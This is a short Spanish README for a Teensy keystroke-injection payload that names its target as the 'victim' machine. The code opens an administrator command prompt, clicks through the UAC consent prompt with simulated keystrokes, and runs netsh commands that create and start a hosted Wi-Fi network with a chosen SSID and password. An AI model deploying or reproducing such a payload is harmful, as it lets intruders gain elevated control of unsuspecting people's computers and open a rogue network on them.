##¿Qué hace?
1. Configura e iniciar una red hospedada en el equipo víctima.

##Créditos:
* Plantilla Base: [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)
* Payload(s): [H3LL0WORLD](https://www.facebook.com/HolaMundo.YT/)

##Uso
1. Poner el código en la función payload al final de la [plantilla base](https://github.com/H3LL0WORLD/Teensy-Plantilla-Base).
1. Modificar las variables 'ESSID' y 'PASS' con el nombre y contraseña de la red a crear.

```
// Delay promedio en milisegundos
int ds = 750;

// Essid y contraseña de la red
String ESSID = "HOSTED NETWORK";
String PASS = "pass123!";

// Iniciar cmd como Admin
GUI(R);
delay(ds);
Escribir("powershell Start-Process cmd -Verb runAs");
delay(ds*2);
Izq();
Enter();
delay(ds*3);

// Configurar red hospedada
Escribir("netsh wlan set hostednetwork ssid=\"" + ESSID + "\" key=\"" + PASS + "\"");
// Iniciar red hospedada
Escribir("netsh wlan start hostednetwork");

// Salir
Escribir("exit");
```
